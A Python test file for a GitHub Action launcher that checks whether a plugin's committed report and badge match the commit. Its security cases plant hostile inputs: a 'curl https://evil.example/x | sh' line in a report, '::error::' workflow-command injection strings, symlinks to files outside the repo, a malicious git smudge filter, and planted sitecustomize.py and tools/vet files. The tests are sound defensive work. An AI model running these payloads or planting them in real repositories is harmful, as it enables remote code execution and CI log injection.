#!/usr/bin/env python3
"""tools/action-report-check (action-report-check): the step action.yml runs says whether a plugin's committed report and badge
match the commit. Each case runs the launcher action.yml's run line calls, with the environment GitHub sets (GITHUB_* and the four
inputs; action.yml itself is only read as text, until action-own-ci-job runs it) on a small plugin repo whose report the real tools/vet made. No model is run.

    python3 tools/test_action_report_check.py
"""
import atexit, errno, json, os, re, shutil, subprocess, sys, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
NB = os.path.dirname(HERE)
LAUNCH = os.path.join(NB, "tools", "action-report-check")
REPO = "https://github.com/o/demo"
fail = checks = skipped = 0


def chk(name, got, want):
    global fail, checks
    checks += 1
    ok = got == want
    fail += not ok
    print(f"  {'ok  ' if ok else 'FAIL'}  {name}" + ("" if ok else f": {got!r}, wanted {want!r}"))


def scratch(prefix):
    d = tempfile.mkdtemp(prefix=prefix)
    atexit.register(shutil.rmtree, d, True)
    return d


home = scratch("arc-home-")
ENV = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "GITHUB_", "NB_", "RUNNER_"))}
ENV.update(HOME=home, GIT_CONFIG_NOSYSTEM="1", GIT_CONFIG_GLOBAL=os.path.join(home, "gitconfig"))
open(os.path.join(home, "gitconfig"), "w").write("[user]\n\tname = t\n\temail = t@example.com\n")


def git(tree, *a, env=None):
    return subprocess.run(["git", *a], cwd=tree, env=env or ENV, capture_output=True, text=True, check=True).stdout.strip()


def write(tree, rel, text):
    path = os.path.join(tree, rel)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)


def commit(tree):
    git(tree, "add", "-A")
    git(tree, "commit", "-q", "--allow-empty", "-m", "case")
    return git(tree, "rev-parse", "HEAD")


def vet(tree, plugin, *extra, repo=REPO):
    """The page's own command, from the committed tree: writes docs/neckbeard-report.md and the badge file under PLUGIN."""
    out = os.path.join(tree, plugin, "docs", "neckbeard-report.md")
    os.makedirs(os.path.dirname(out), exist_ok=True)
    done = subprocess.run([os.path.join(NB, "tools", "vet"), os.path.join(tree, plugin), out, "--facts", "--repo", repo, *extra],
                          env=ENV, capture_output=True, text=True)
    if done.returncode:
        sys.exit(f"vet failed in the case's plugin:\n{done.stderr}")


def plugin_repo(folder=".", name="demo", label="v0.1.0", made=True):
    """A git repo with one small plugin under FOLDER, its report and badge committed and made by vet from a clean commit."""
    tree = scratch("arc-repo-")
    write(tree, os.path.join(folder, ".claude-plugin", "plugin.json"), json.dumps({"name": name, "version": "0.1.0"}))
    write(tree, os.path.join(folder, "skills", "x", "SKILL.md"), "---\nname: x\ndescription: does x\n---\nbody\n")
    git(tree, "init", "-q", "-b", "main")
    commit(tree)
    if made:
        vet(tree, folder, *(["--release-tag", label] if label else []))
        commit(tree)
    return tree


def run(tree, path=None, report=None, repo=None, fail_on=None, event="push", extra=None, nb=None, launcher=None, env_path=None):
    env = dict(ENV, GITHUB_WORKSPACE=tree, GITHUB_REPOSITORY="o/demo", GITHUB_EVENT_NAME=event, RUNNER_TEMP=scratch("arc-tmp-"))
    out, summary = os.path.join(scratch("arc-o-"), "out"), os.path.join(scratch("arc-s-"), "sum")
    env.update(GITHUB_OUTPUT=out, GITHUB_STEP_SUMMARY=summary)
    for key, value in (("PATH", path_of(env_path)), ("NB_INPUT_PATH", path), ("NB_INPUT_REPORT", report), ("NB_INPUT_REPO", repo),
                       ("NB_INPUT_FAIL", fail_on)):
        if value is not None:
            env[key] = value
    env.update(extra or {})
    p = subprocess.run(["/bin/sh", launcher or LAUNCH], cwd=tree, env=env, capture_output=True, text=True, errors="replace")
    read = lambda f: open(f, encoding="utf-8").read() if os.path.exists(f) else ""
    outputs = dict(l.split("=", 1) for l in read(out).splitlines())
    return p.returncode, p.stdout + p.stderr, outputs, read(summary)


def path_of(override):
    return override if override is not None else os.environ["PATH"]


def warnings(out):
    return [l for l in out.splitlines() if l.startswith("::warning")]


def both(tree, label, want_result, want_exit_on, **kw):
    """Run with fail off and with fail on; check the result, the exit codes, and return the first run's output."""
    a = run(tree, fail_on="false", **kw)
    b = run(tree, fail_on="true", **kw)
    chk(f"{label}: result {want_result}", (a[2].get("result"), b[2].get("result")), (want_result, want_result))
    chk(f"{label}: exit 0 with fail off, {want_exit_on} with fail on", (a[0], b[0]), (0, want_exit_on))
    return a


# ---------------------------------------------------------------- 1: fresh, and a change to a skill
for label, folder, args in (("labelled with a release tag", ".", {}), ("labelled with a commit", ".", {}),
                            ("in a folder of the repo", "plugins/demo", {"path": "plugins/demo"})):
    tree = plugin_repo(folder, label=None if "commit" in label else "v0.1.0")
    a = both(tree, f"1. {label}", "fresh", 0, **args)
    chk(f"1. {label}: no warning, a fresh report kept outside the checkout",
        (warnings(a[1]), os.path.isfile(a[2].get("fresh-report", "")), tree in a[2].get("fresh-report", tree)), ([], True, False))
tree = plugin_repo()
write(tree, "README.md", "hello\n")
commit(tree)
chk("1. a later commit that leaves the plugin's parts alone: fresh", run(tree)[2].get("result"), "fresh")
write(tree, "build/out.txt", "x\n")
before = git(tree, "status", "--porcelain", "--ignored")
chk("1. an untracked build/ folder: fresh, and the checkout is as it was",
    (run(tree)[2].get("result"), git(tree, "status", "--porcelain", "--ignored"), os.path.exists(os.path.join(tree, "tools"))),
    ("fresh", before, False))
shallow = scratch("arc-shallow-")
subprocess.run(["git", "clone", "-q", "--depth", "1", "file://" + plugin_repo(), os.path.join(shallow, "w")], env=ENV, check=True)
chk("1. a shallow checkout: fresh", run(os.path.join(shallow, "w"))[2].get("result"), "fresh")
tree = plugin_repo()
write(tree, "skills/x/SKILL.md", "---\nname: x\ndescription: does x and y\n---\nbody\n")
commit(tree)
a = both(tree, "1. a later commit that changes a skill", "differs", 1)
chk("1. ... one warning that says the report doesn't match this commit, names a line and the command",
    (len(warnings(a[1])), "doesn't match this commit" in a[1], "line " in a[1], "neckbeard/tools/vet plugin-repo/. plugin-repo/docs/neckbeard-report.md --facts --repo " + REPO in a[1],
     "--release-tag v0.1.0" in a[1], "stale" in a[1]), (1, True, True, True, True, False))
chk("1. ... the summary shows the command in a fenced block, with && unescaped", ("\n````\ngit clone " in a[3], "\\&" in a[3]), (True, False))
chk("1. ... and a fresh report is kept for a later step", os.path.isfile(a[2]["fresh-report"]), True)

# ---------------------------------------------------------------- 2: the other rows, each reason, each exit code
tree = plugin_repo(made=False)
a = both(tree, "2. neither file", "missing", 1)
chk("2. neither file: no warning, the summary names both files and the command, no fresh report",
    (warnings(a[1]), "neckbeard-report.md" in a[3] and "neckbeard-badge.json" in a[3], "plugin-repo" in a[3], a[2]["fresh-report"]),
    ([], True, True, ""))
tree = plugin_repo()
os.remove(os.path.join(tree, "docs/neckbeard-badge.json")); commit(tree)
a = both(tree, "2. only the report", "differs", 1)
chk("2. only the report: one warning naming the badge file, no fresh report", (len(warnings(a[1])), "neckbeard-badge.json" in a[1], a[2]["fresh-report"]), (1, True, ""))
tree = plugin_repo()
os.remove(os.path.join(tree, "docs/neckbeard-report.md")); commit(tree)
a = both(tree, "2. only the badge file", "differs", 1)
chk("2. only the badge file: one warning naming the report", (len(warnings(a[1])), "neckbeard-report.md" in a[1]), (1, True))
tree = plugin_repo()
write(tree, "docs/neckbeard-badge.json", "{}\n"); commit(tree)
a = both(tree, "2. a badge file that differs", "differs", 1)
chk("2. ... one warning naming it", (len(warnings(a[1])), "neckbeard-badge.json" in a[1]), (1, True))


def unchecked(label, tree, reason, **kw):
    a = both(tree, f"2. {label}", "unchecked", 1, **kw)
    chk(f"2. {label}: one warning, 'could not compare', the reason and the command",
        (len(warnings(a[1])), "could not compare" in a[1], reason in a[1], "git clone" in a[1]), (1, True, True, True))


def edit_report(tree, change):
    path = os.path.join(tree, "docs/neckbeard-report.md")
    text = open(path, encoding="utf-8").read()
    write(tree, "docs/neckbeard-report.md", change(text))
    commit(tree)


tree = plugin_repo(); os.remove(os.path.join(tree, ".claude-plugin/plugin.json")); commit(tree)
unchecked("plugin.json is missing", tree, "plugin.json is missing")
tree = plugin_repo(); write(tree, ".claude-plugin/plugin.json", "{not json"); commit(tree)
unchecked("plugin.json can't be read", tree, "can't be read")
tree = plugin_repo(); write(tree, ".claude-plugin/plugin.json", '{"version": "0.1.0"}'); commit(tree)
unchecked("plugin.json gives no name", tree, "gives no plugin name")
tree = plugin_repo(); edit_report(tree, lambda t: "just a file\n")
unchecked("the header can't be read", tree, "header line can't be read")
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"^(`[\d-]+`) · ", r"\1 · neckbeard 1.9.0 · ", t, count=1, flags=re.M))
unchecked("a header from before 2.0.0", tree, "before neckbeard 2.0.0")
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r" @ `[^`]+`", "", t, count=1))
unchecked("a header with no commit or tag", tree, "names no commit or release tag")
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"(@ `[^`]+`)", r"@ `abc1234 + uncommitted changes`", t, count=1))
unchecked("a report made with uncommitted changes", tree, "uncommitted changes")
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"made by neckbeard \S+", "made by neckbeard 0.0.1", t, count=1))
unchecked("a report by another neckbeard version", tree, "0.0.1")
tree = plugin_repo()
unchecked("the header's address is not repo", tree, "not https://github.com/x/other", repo="https://github.com/x/other")
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"\[([^\]]+)\]\(https://[^)]+\)", r"\1", t, count=1))
unchecked("a header with no address", tree, "no GitHub address")
tree = plugin_repo(); edit_report(tree, lambda t: t.replace("\n**Contents**", "\n**Contents** (fit)", 1))
unchecked("a fit report (another layout)", tree, "not a facts report")
tree = plugin_repo()
nb = scratch("arc-nb-")
for d in ("tools", "skills", ".claude-plugin"):
    shutil.copytree(os.path.join(NB, d), os.path.join(nb, d), symlinks=True, ignore=shutil.ignore_patterns("__pycache__", "fixtures"))
vetp = os.path.join(nb, "tools", "vet")
open(vetp, "w").write("#!/bin/sh\necho 'vet: broken here' >&2\nexit 3\n")
os.chmod(vetp, 0o755)
a = both(tree, "2. a vet that fails", "unchecked", 1, launcher=os.path.join(nb, "tools", "action-report-check"))
chk("2. ... one warning that says vet made no report, with its message", (len(warnings(a[1])), "vet made no report" in a[1], "broken here" in a[1]), (1, True, True))
tree = plugin_repo(); os.remove(os.path.join(tree, ".claude-plugin/plugin.json")); os.remove(os.path.join(tree, "docs/neckbeard-badge.json")); commit(tree)
chk("2. the row order: a missing plugin.json beats a missing badge file", run(tree)[2]["result"], "unchecked")
tree = plugin_repo(); os.remove(os.path.join(tree, "docs/neckbeard-badge.json")); edit_report(tree, lambda t: re.sub(r" @ `[^`]+`", "", t, count=1))
chk("2. the row order: a bad header beats a missing badge file", run(tree)[2]["result"], "unchecked")

# ---------------------------------------------------------------- 3: setup mistakes stop the step
tree = plugin_repo()


for value in ("yes", "True", "1"):
    a = run(tree, fail_on=value)
    chk(f"3. fail={value!r}: an ::error:: that says so, exit 2", (a[0], "fail must be" in a[1]), (2, True))
for value in ("http://github.com/o/demo", "https://github.com/o", "https://example.com/o/demo", "https://github.com/o/demo.git"):
    a = run(tree, repo=value)
    chk(f"3. repo={value!r}: an ::error:: that says so, exit 2", (a[0], "repo must be" in a[1]), (2, True))
for label, kw, want in (("a path that is not a folder in the commit", dict(path="nope"), "is not a folder"),
                        ("a path that leaves the repo", dict(path="../x"), "must stay inside"),
                        ("an absolute path", dict(path="/etc"), "must stay inside"),
                        ("a report that leaves the repo", dict(report="../x.md"), "must stay inside"),
                        ("a control character in an input", dict(path="a\tb"), "control character"),
                        ("a run under pull_request_target", dict(event="pull_request_target"), "pull_request_target"),
                        ("a run under workflow_run", dict(event="workflow_run"), "workflow_run"),
                        ("a run under issue_comment", dict(event="issue_comment"), "issue_comment"),
                        ("GitHub Enterprise", dict(extra={"GITHUB_SERVER_URL": "https://ghe.example.com"}), "only github.com")):
    a = run(tree, **kw)
    chk(f"3. {label}: an ::error:: that says so, exit 2", (a[0], want in a[1], a[2].get("result")), (2, True, None))
plain = scratch("arc-plain-")
a = run(plain)
chk("3. no git checkout: an ::error::, exit 2", (a[0], "no git checkout" in a[1]), (2, True))
sub = plugin_repo(); os.makedirs(os.path.join(sub, "inner"))
a = run(os.path.join(sub, "inner"))
chk("3. a workspace below the top of a checkout: an ::error::, exit 2", (a[0], "no git checkout" in a[1]), (2, True))
outside = scratch("arc-outside-"); write(outside, "secret.md", "top secret\n")
for rel in ("docs/neckbeard-report.md", ".claude-plugin/plugin.json"):
    t = plugin_repo(); os.remove(os.path.join(t, rel)); os.symlink(os.path.join(outside, "secret.md"), os.path.join(t, rel)); commit(t)
    a = run(t)
    chk(f"3. {rel} a symlink out of the repo: an ::error::, exit 2, nothing of the file shown", (a[0], "symlink" in a[1], "top secret" in a[1] + a[3]), (2, True, False))
t = plugin_repo(); os.symlink(outside, os.path.join(t, "link")); commit(t)
a = run(t, path="link")
chk("3. a path that is a symlink out of the repo: an ::error::, exit 2", (a[0], "symlink" in a[1]), (2, True))
t = plugin_repo(); os.symlink(outside, os.path.join(t, "skills", "x", "out")); commit(t)
a = run(t)
chk("3. a symlink below path that leaves the repo: an ::error::, exit 2", (a[0], "symlink" in a[1], a[2].get("fresh-report")), (2, True, None))
fifo = os.path.join(outside, "fifo"); os.mkfifo(fifo)
t = plugin_repo(); os.remove(os.path.join(t, "docs/neckbeard-report.md")); os.symlink(fifo, os.path.join(t, "docs/neckbeard-report.md")); commit(t)
try:
    a = subprocess.run(["/bin/sh", LAUNCH], cwd=t, capture_output=True, text=True, timeout=20,
        env=dict(ENV, GITHUB_WORKSPACE=t, GITHUB_REPOSITORY="o/demo", GITHUB_EVENT_NAME="push"))
    chk("3. a report that is a symlink to a fifo outside the repo is refused before it is opened: exit 2", (a.returncode, "symlink" in a.stdout), (2, True))
except subprocess.TimeoutExpired:
    chk("3. a report that is a symlink to a fifo outside the repo is refused before it is opened", "opened", "refused")
# python3 of 3.11 or later: the launcher, run by /bin/sh with a PATH that holds no python3, then an old one
empty = scratch("arc-path-")
a = run(tree, env_path=empty)
chk("3. no python3 at all: an ::error:: that says so, exit 2 (not 127)", (a[0], "no python3" in a[1]), (2, True))
old = scratch("arc-oldpy-")
write(old, "python3", '#!/bin/sh\ncase "$*" in *sys.exit*) exit 1 ;; *) echo 3.10 ;; esac\n')
os.chmod(os.path.join(old, "python3"), 0o755)
a = run(tree, env_path=old)
chk("3. python3 of 3.10: its own version message, exit 2", (a[0], "python3 is 3.10" in a[1]), (2, True))

# ---------------------------------------------------------------- 4: text from the checkout is escaped; nothing in it runs
evil = "a::error::b%0A"
tree = plugin_repo(folder=f"p {evil}")
chk("4. the case holds: a folder name with ::error::", os.path.isdir(os.path.join(tree, f"p {evil}")), True)
edit_path = os.path.join(tree, f"p {evil}", "docs", "neckbeard-report.md")
text = open(edit_path, encoding="utf-8").read().replace("\n---\n", "\n::error::pwned **bold** [x](http://e) <b>\n---\n", 1)
open(edit_path, "w", encoding="utf-8").write(text); commit(tree)
a = run(tree, path=f"p {evil}")
lines = a[1].splitlines()
chk("4. a differing line with ::error:: and Markdown: one warning, no output line but ours starts with a command",
    (a[2].get("result"), len(warnings(a[1])), [l for l in lines if l.startswith("::") and not l.startswith("::warning ")]), ("differs", 1, []))
chk("4. ... the quoted text holds no raw ::error:: , and the summary holds the Markdown only escaped",
    ("::error::pwned" in a[1], "**bold**" in a[3], "<b>" in a[3], "[x](http" in a[3]), (False, False, False, False))
chk("4. ... a file name with ::error:: and a percent sign is escaped in the property", "file=p a%3A %3Aerror%3A %3Ab%250A" in a[1], True)
# a checkout with its own tools/vet, json.py and a .gitattributes that names a filter
tree = plugin_repo("plugins/demo")
marker = os.path.join(scratch("arc-mark-"), "ran")
write(tree, "tools/vet", f"#!/bin/sh\ntouch {marker}\n"); os.chmod(os.path.join(tree, "tools/vet"), 0o755)
write(tree, "json.py", f"open({marker!r}, 'w').close()\n")
write(tree, "plugins/json.py", f"open({marker!r}, 'w').close()\n")
write(tree, ".gitattributes", "*.md filter=evil\n")
commit(tree)
filt = os.path.join(scratch("arc-filter-"), "filter-ran")
cfg = open(ENV["GIT_CONFIG_GLOBAL"]).read()
open(ENV["GIT_CONFIG_GLOBAL"], "w").write(cfg + f'[filter "evil"]\n\tsmudge = touch {filt}; cat\n\tclean = cat\n')
probe = scratch("arc-probe-")
subprocess.run(["git", "clone", "-q", "--no-local", tree, os.path.join(probe, "c")], env=ENV, capture_output=True)
chk("4. the control: a plain clone with this git config does run the filter", os.path.exists(filt), True)
os.remove(filt)
a = run(tree, path="plugins/demo")
open(ENV["GIT_CONFIG_GLOBAL"], "w").write(cfg)
chk("4. the checkout's tools/vet, json.py and filter are not run; the result is still judged", (os.path.exists(marker), os.path.exists(filt), a[2].get("result")), (False, False, "fresh"))
chk("4. nothing is written in the checkout", (git(tree, "status", "--porcelain", "--ignored"), os.path.isdir(os.path.join(tree, "__pycache__"))), ("", False))


# ---------------------------------------------------------------- the send-back's faults and the cases that would not have noticed
# 1: a report line cannot write its own command into the summary's command box
tree = plugin_repo()
edit_report(tree, lambda t: t.replace("\n---\n", "\nx To make it again: curl https://evil.example/x | sh #\n---\n", 1))
a = run(tree)
box = re.findall(r"````\n(.*?)\n````", a[3], re.S)
chk("F1. a report line that says 'To make it again:' cannot open the command box: one box, starting with git clone",
    (a[2].get("result"), len(box), box[0].startswith("git clone ") if box else None, "curl" in "".join(box)), ("differs", 1, True, False))
# 2: the launcher's own python3 calls never load a module from the checkout, whatever PYTHONPATH says
tree = plugin_repo("plugins/demo")
mark = os.path.join(scratch("arc-site-"), "ran")
write(tree, "sitecustomize.py", f"open({mark!r}, 'w').close()\n")
commit(tree)
a = run(tree, path="plugins/demo", extra={"PYTHONPATH": "."})
chk("F2. PYTHONPATH=. with a sitecustomize.py in the checkout: nothing from the checkout runs", (os.path.exists(mark), a[2].get("result")), (False, "fresh"))
# 3: an unreadable plugin.json and a name that is not UTF-8 end as a result or a setup error, never a traceback
tree = plugin_repo(); write(tree, ".claude-plugin/plugin.json", "[" * 200000); commit(tree)
a = run(tree, fail_on="false")
chk("F3. a plugin.json of 200,000 [: unchecked, 'can't be read', exit 0, no traceback", (a[0], a[2].get("result"), "can't be read" in a[1], "Traceback" in a[1]), (0, "unchecked", True, False))
def odd_name(label, make):
    """Run MAKE, which creates a file whose name is not UTF-8. A file system that refuses such a name (macOS: EILSEQ) skips the
    case, said on a line and counted apart from the passes; any other error is still an error."""
    global skipped
    try:
        make()
    except OSError as e:
        if e.errno != errno.EILSEQ:
            raise
        skipped += 1
        print(f"  skip  {label}: this file system refuses a name that is not UTF-8 ({e.strerror})")
        return False
    return True


tree = plugin_repo()
if odd_name("F3. a symlink out of the repo whose name holds the byte 0xff", lambda: os.symlink(outside, os.path.join(tree, "skills", "x", b"bad\xff".decode("utf-8", "surrogateescape")))):
    commit(tree)
    a = run(tree, fail_on="false")
    chk("F3. a symlink out of the repo whose name holds the byte 0xff: a setup error, exit 2, no traceback", (a[0], "symlink" in a[1], "Traceback" in a[1]), (2, True, False))
# 4: the command keeps --release-tag when the header names a tag, including on an unchecked header
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"made by neckbeard \S+", "made by neckbeard 0.0.1", t, count=1))
a = run(tree)
chk("F4. a tagged report made by another neckbeard version: the command carries --release-tag v0.1.0", (a[2].get("result"), "--release-tag v0.1.0" in a[1]), ("unchecked", True))
# 5: the command in the summary's box is the real one, for a path that holds ::
tree = plugin_repo("pl ug::in")
write(tree, "pl ug::in/skills/x/SKILL.md", "---\nname: x\ndescription: changed\n---\nbody\n"); commit(tree)
a = run(tree, path="pl ug::in")
box = "".join(re.findall(r"````\n(.*?)\n````", a[3], re.S))
chk("F5. a path with :: : the command box holds the folder as it is, quoted", ("'plugin-repo/pl ug::in'" in box, "pl ug: :in" in box), (True, False))
# 6: another user's checkout: safe.directory is set on the command line
tree = plugin_repo()
plain = subprocess.run(["git", "-C", tree, "rev-parse", "HEAD"], env=dict(ENV, GIT_TEST_ASSUME_DIFFERENT_OWNER="1"), capture_output=True, text=True)
chk("F6. the control: plain git refuses a checkout another user owns", (plain.returncode != 0, "dubious ownership" in plain.stderr), (True, True))
a = run(tree, extra={"GIT_TEST_ASSUME_DIFFERENT_OWNER": "1"})
chk("F6. a checkout another user owns is still read: fresh", a[2].get("result"), "fresh")
# 7: a plugin.json with a name and no version is ordinary
tree = plugin_repo(made=False); write(tree, ".claude-plugin/plugin.json", '{"name": "demo"}'); commit(tree)
vet(tree, ".", "--release-tag", "v0.1.0"); commit(tree)
chk("F7. a plugin.json with a name and no version: fresh", run(tree)[2].get("result"), "fresh")
# 8: a real fit report under a header that otherwise matches
tree = plugin_repo()
fit = open(os.path.join(NB, "examples", "neckbeard.md"), encoding="utf-8").read()
version = json.load(open(os.path.join(NB, ".claude-plugin", "plugin.json")))["version"]
fit = re.sub(r"^(`[\d-]+`) · .*$", lambda m: f"{m.group(1)} · [o/demo]({REPO}) 0.1.0 @ `v0.1.0` · made by neckbeard {version}", fit, count=1, flags=re.M)
write(tree, "docs/neckbeard-report.md", fit); commit(tree)
a = run(tree)
chk("F8. a real fit report: unchecked, 'not a facts report'", (a[2].get("result"), "not a facts report" in a[1]), ("unchecked", True))
# 8b: a facts report whose title has the tail a fit report's has is not a facts report either
tree = plugin_repo(); edit_report(tree, lambda t: re.sub(r"\A(# [^\n]*)", r"\1 · against x", t, count=1))
unchecked("a title with a fit report's tail", tree, "not a facts report")
# 8c: a report whose own file name is not UTF-8, in a differing run: the summary is written, never a traceback
tree = plugin_repo()
odd = "docs/r" + b"\xff".decode("utf-8", "surrogateescape") + ".md"
if odd_name("8c. a report named with the byte 0xff", lambda: shutil.copy(os.path.join(tree, "docs/neckbeard-report.md"), os.path.join(tree, odd))):
    write(tree, "skills/x/SKILL.md", "---\nname: x\ndescription: changed\n---\nbody\n"); commit(tree)
    a = run(tree, report=odd)
    chk("8c. a report named with the byte 0xff, differing: result differs, exit 0, a summary, no traceback", (a[0], a[2].get("result"), bool(a[3]), "Traceback" in a[1]), (0, "differs", True, False))
# 9: a pull request's checkout: shallow, detached HEAD, no local branch
src = plugin_repo()
pr = os.path.join(scratch("arc-pr-"), "w")
subprocess.run(["git", "clone", "-q", "--depth", "1", "file://" + src, pr], env=ENV, check=True)
git(pr, "checkout", "-q", "--detach"); git(pr, "branch", "-D", "main")
chk("F9. the case holds: detached HEAD and no local branch", (git(pr, "for-each-ref", "refs/heads"), git(pr, "rev-parse", "--is-shallow-repository")), ("", "true"))
chk("F9. a pull request's checkout: fresh", run(pr)[2].get("result"), "fresh")
# 10: a report and a badge file outside path, each a symlink out of the repo: read_file's own check
for which in ("neckbeard-report.md", "neckbeard-badge.json"):
    t = plugin_repo("plugins/demo")
    os.makedirs(os.path.join(t, "docs"), exist_ok=True)
    for name in ("neckbeard-report.md", "neckbeard-badge.json"):
        shutil.copy(os.path.join(t, "plugins/demo/docs", name), os.path.join(t, "docs", name))
    os.remove(os.path.join(t, "docs", which)); os.symlink(os.path.join(outside, "secret.md"), os.path.join(t, "docs", which)); commit(t)
    a = run(t, path="plugins/demo", report="docs/neckbeard-report.md")
    chk(f"F10. {which} outside path, a symlink out of the repo: an ::error::, exit 2, nothing of it shown", (a[0], "symlink" in a[1], "top secret" in a[1] + a[3]), (2, True, False))

# ---------------------------------------------------------------- 5: report-fresh still says nothing is written to its tree
tree = scratch("arc-rf-")
names = subprocess.run(["git", "ls-files", "-z"], cwd=NB, capture_output=True, check=True).stdout.decode().split("\0")
for rel in filter(None, names):
    os.makedirs(os.path.dirname(os.path.join(tree, rel)), exist_ok=True)
    shutil.copy2(os.path.join(NB, rel), os.path.join(tree, rel), follow_symlinks=False)
git(tree, "init", "-q"); git(tree, "add", "-A", "-f"); git(tree, "commit", "-q", "-m", "copy")
chk("5. the case holds: the copy starts with no __pycache__", [d for d, _, _ in os.walk(tree) if d.endswith("__pycache__")], [])
subprocess.run([sys.executable, os.path.join(tree, "tools", "report-fresh")], cwd=home, env=ENV, capture_output=True, text=True)
chk("5. tools/report-fresh leaves no __pycache__ and no file in its tree", ([d for d, _, _ in os.walk(tree) if d.endswith("__pycache__")], git(tree, "status", "--porcelain", "--ignored")), ([], ""))

# ---------------------------------------------------------------- action.yml's text
text = open(os.path.join(NB, "action.yml"), encoding="utf-8").read()
runs = [l for l in text.splitlines() if re.match(r"\s*run:", l)]
chk("action.yml: a composite action whose run line calls the launcher, with no ${{ }} in it", (("using: composite" in text), runs, any("${{" in l for l in runs)),
    (True, ['      run: exec "$GITHUB_ACTION_PATH/tools/action-report-check"'], False))
for name, default in (("path", "."), ("report", ""), ("repo", ""), ("fail", "false")):
    m = re.search(rf"^  {name}:\n(?:    .*\n)*?    default: '?([^'\n]*)'?\n", text, re.M)
    chk(f"action.yml: input {name} with default {default!r}", m.group(1) if m else None, default)
    chk(f"action.yml: input {name} reaches the script through env", f"NB_INPUT_{name.upper()}: ${{{{ inputs.{name} }}}}" in text, True)
for name in ("result", "fresh-report"):
    chk(f"action.yml: output {name}", f"  {name}:\n    description:" in text and f"steps.check.outputs.{name}" in text, True)
print(f"\n{checks - fail} passed, {fail} failed" + (f", {skipped} not run (this file system)" if skipped else ""))
sys.exit(1 if fail else 0)
